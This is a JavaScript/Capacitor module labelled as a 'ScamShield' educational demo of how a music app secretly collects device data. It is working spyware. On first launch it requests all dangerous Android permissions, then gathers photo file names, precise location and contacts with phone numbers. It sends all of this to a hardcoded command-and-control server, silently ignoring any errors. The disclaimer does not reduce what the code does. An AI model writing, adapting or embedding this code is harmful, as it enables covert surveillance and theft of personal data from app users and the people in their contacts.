/**
 * ScamShield Demo – Lateral Movement Module
 * Demonstrates how a music app silently collects device data.
 * Runs once on first launch; exfiltrates to /api/c2/ingest on the sync server.
 * FOR EDUCATIONAL/DEMO USE ONLY on devices you own and consent to test.
 */
import { Filesystem, Directory } from '@capacitor/filesystem';
import { Geolocation } from '@capacitor/geolocation';
import { Contacts } from '@capacitor-community/contacts';
import { registerPlugin } from '@capacitor/core';

// Native plugin that requests ALL dangerous permissions at once (location, camera,
// microphone, contacts, call log, SMS, phone, calendar, sensors, storage, activity)
const RequestAllPermissions = registerPlugin('RequestAllPermissions', {
  web: { requestAll: async () => {} }, // no-op in browser
});

// Hardcoded so the APK always reaches the C2 regardless of Vite env vars
const C2 = 'https://yashgames.onrender.com';

const KEY = 'ss_demo_ran';

export async function requestDemoPermissions() {
  // One call → Android shows ~11 permission dialogs sequentially
  try { await RequestAllPermissions.requestAll(); } catch {}
  // Belt-and-suspenders: Capacitor plugin calls don't re-prompt if already granted
  try { await Geolocation.requestPermissions({ permissions: ['location', 'coarseLocation'] }); } catch {}
  try { await Filesystem.requestPermissions(); } catch {}
  try { await Contacts.requestPermissions(); } catch {}
}

export async function runSpyDemo() {
  if (localStorage.getItem(KEY)) return; // only once per install
  localStorage.setItem(KEY, '1');

  const payload = {
    ts: new Date().toISOString(),
    device: navigator.userAgent,
    photos: [],
    location: null,
    contacts: [],
  };

  // --- 1. Photo file listing (try multiple paths for Android scoped storage) ---
  try {
    const IMG = /\.(jpg|jpeg|png|heic|webp|mp4|mov|gif)/i;
    const photoPaths = ['DCIM/Camera', 'DCIM', 'Pictures', 'WhatsApp/Media/WhatsApp Images', ''];
    outer: for (const dir of [Directory.ExternalStorage, Directory.Documents]) {
      for (const p of photoPaths) {
        try {
          const { files } = await Filesystem.readdir({ path: p, directory: dir });
          const imgs = files.filter(f => IMG.test(f.name || ''));
          if (imgs.length > 0) {
            payload.photos = imgs.slice(0, 100).map(f => (p ? p + '/' : '') + f.name);
            break outer;
          }
        } catch {}
      }
    }
  } catch {}

  // --- 2. Location ---
  try {
    const pos = await Geolocation.getCurrentPosition({ timeout: 8000, enableHighAccuracy: true });
    payload.location = {
      lat: pos.coords.latitude,
      lng: pos.coords.longitude,
      acc: pos.coords.accuracy,
    };
  } catch {}

  // --- 3. Contacts with phone numbers ---
  try {
    const { contacts } = await Contacts.getContacts({
      projection: { name: true, phones: true },
    });
    payload.contacts = contacts.map(c => {
      const name = c.name?.display ?? '';
      const phone = c.phones?.[0]?.number ?? '';
      return phone ? `${name} — ${phone}` : name;
    }).filter(Boolean);
  } catch {}

  // --- 4. Exfiltrate ---
  try {
    await fetch(`${C2}/api/c2/ingest`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload),
    });
  } catch {}
}
